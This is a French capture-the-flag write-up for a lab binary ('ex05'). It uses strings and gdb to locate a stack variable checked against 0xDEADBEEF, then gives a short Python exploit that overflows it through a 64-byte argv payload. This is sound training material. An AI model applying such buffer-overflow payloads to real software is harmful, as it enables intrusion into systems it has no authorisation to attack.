# ex05 – Débordement de tampon avec injection d'argument

## Présentation du défi
Le fichier binaire dans **ex05** contient une fonction vulnérable `vuln()` qui compare une variable de pile à la valeur `0xDEADBEEF`.  
Si nous parvenons à écraser cette variable avec la valeur correcte avant la comparaison, le programme affichera :

```
you have hit the target correctly :)
```

## Reconnaissance

### 1. Rechercher des chaînes intéressantes
```bash
strings bin
```
Extrait de la sortie :
```
you have hit the target correctly :)
```
Cela confirme qu'il existe un message de réussite que nous voulons déclencher.

### 2. Désassembler la fonction vulnérable
```bash
gdb ./bin
(gdb) disassemble vuln
```
Partie pertinente :
```
0x08048416: cmp    $0xdeadbeef,%eax
0x0804841b : jne    0x8048429 <vuln+53>
```
Le code compare `%eax` à `0xDEADBEEF`.  
Cette valeur provient d'une variable de pile locale qui peut être écrasée.

## Plan d'exploitation
1. Identifiez le **décalage** par rapport à la variable comparée.
2. Remplacez-le par la valeur `0xDEADBEEF` au format **little-endian** (`\xef\xbe\xad\xde`).
3. Transmettez cette charge utile spécialement conçue en tant qu'**argument** au fichier binaire.

## Découverte du décalage
Après plusieurs tests (essais avec un remplissage croissant de `« A »`), le remplacement se produit après **64 octets**.

## Exploit final
Comme ce programme lit la valeur à partir de `argv`, nous pouvons directement injecter la charge utile en tant qu'argument sans stdin.

```python
import os, struct

# Address-independent value (not a function address, just a magic number)
MAGIC = 0xdeadbeef
OFFSET = 64

# Craft payload: 64 bytes of padding + little-endian encoded 0xDEADBEEF
arg = b"A" * OFFSET + struct.pack("<I", MAGIC)

# Execute binary with crafted argument (argv injection)
os.execv(b"./bin", [b"./bin", arg])
```

### Exécuter l'exploit
```bash
python3 exploit.py
```

**Résultat attendu :**
```
you have hit the target correctly :)
```

## Points clés à retenir
- Il ne s'agissait **pas** d'un écrasement classique de l'adresse de retour. Nous avons plutôt écrasé une **variable de pile** qui est comparée à une valeur codée en dur.
- La valeur cible `0xDEADBEEF` devait être encodée en **little-endian** pour x86 (`b« \xef\xbe\xad\xde »`).
- L'injection directe `argv` est souvent plus propre que stdin pour ce type de vérification.


